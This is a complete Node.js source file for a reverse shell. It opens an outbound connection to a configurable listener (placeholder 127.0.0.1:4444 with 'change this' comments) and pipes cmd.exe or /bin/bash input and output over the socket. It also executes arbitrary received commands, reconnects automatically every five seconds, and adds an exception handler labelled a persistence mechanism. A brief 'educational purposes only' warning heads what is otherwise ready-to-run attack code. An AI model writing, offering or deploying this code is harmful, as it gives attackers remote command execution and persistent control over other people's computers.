// Reverse Shell in Pure JavaScript (Node.js)
// WARNING: For educational purposes only - unauthorized use is illegal

const net = require('net');
const child_process = require('child_process');

class ReverseShell {
  constructor(host, port) {
    this.host = host;
    this.port = port;
    this.socket = null;
    this.connected = false;
    this.shell = null;
  }
  
  connect() {
    this.socket = net.connect(this.port, this.host, () => {
      this.connected = true;
      console.log(`[+] Connected to ${this.host}:${this.port}`);
      this.startShell();
    });
    
    this.socket.on('data', (data) => {
      if (this.shell) {
        this.shell.stdin.write(data);
      } else {
        this.handleCommand(data.toString().trim());
      }
    });
    
    this.socket.on('close', () => {
      this.cleanup();
      console.log('[-] Connection closed');
      // Attempt to reconnect
      setTimeout(() => this.connect(), 5000);
    });
    
    this.socket.on('error', (err) => {
      this.cleanup();
      console.log(`[!] Connection error: ${err.message}`);
      setTimeout(() => this.connect(), 5000);
    });
  }
  
  startShell() {
    if (this.shell) {
      this.shell.kill();
    }
    
    try {
      // Spawn shell based on OS
      this.shell = child_process.spawn(this.getShellCommand(), {
        shell: true,
        stdio: ['pipe', 'pipe', 'pipe']
      });
      
      // Pipe shell output to socket
      this.shell.stdout.on('data', (data) => {
        this.socket.write(data);
      });
      
      this.shell.stderr.on('data', (data) => {
        this.socket.write(data);
      });
      
      this.shell.on('exit', () => {
        this.socket.write('Shell process terminated\n');
        this.shell = null;
      });
      
    } catch (err) {
      this.socket.write(`Failed to spawn shell: ${err.message}\n`);
    }
  }
  
  getShellCommand() {
    switch (process.platform) {
      case 'win32':
        return 'cmd.exe';
      case 'linux':
      case 'darwin':
        return '/bin/bash';
      default:
        return '/bin/sh';
    }
  }
  
  handleCommand(cmd) {
    if (!cmd) return;
    
    if (cmd === 'exit') {
      this.socket.end();
      return;
    }
    
    if (cmd === 'shell') {
      this.startShell();
      return;
    }
    
    try {
      child_process.exec(cmd, (err, stdout, stderr) => {
        if (err) {
          this.socket.write(err.message + '\n');
          return;
        }
        if (stdout) this.socket.write(stdout);
        if (stderr) this.socket.write(stderr);
      });
    } catch (err) {
      this.socket.write(`Command execution failed: ${err.message}\n`);
    }
  }
  
  cleanup() {
    this.connected = false;
    if (this.shell) {
      this.shell.kill();
      this.shell = null;
    }
  }
}

// Configuration - Replace with your listener's IP and port
const LISTENER_IP = '127.0.0.1';  // Change this to your listener
const LISTENER_PORT = 4444;      // Change this port

// Create and start the reverse shell
const shell = new ReverseShell(LISTENER_IP, LISTENER_PORT);
shell.connect();

// Persistence mechanism (optional)
process.on('uncaughtException', () => {
  shell.cleanup();
  setTimeout(() => shell.connect(), 5000);
});

console.log(`Reverse shell attempting to connect to ${LISTENER_IP}:${LISTENER_PORT}`);
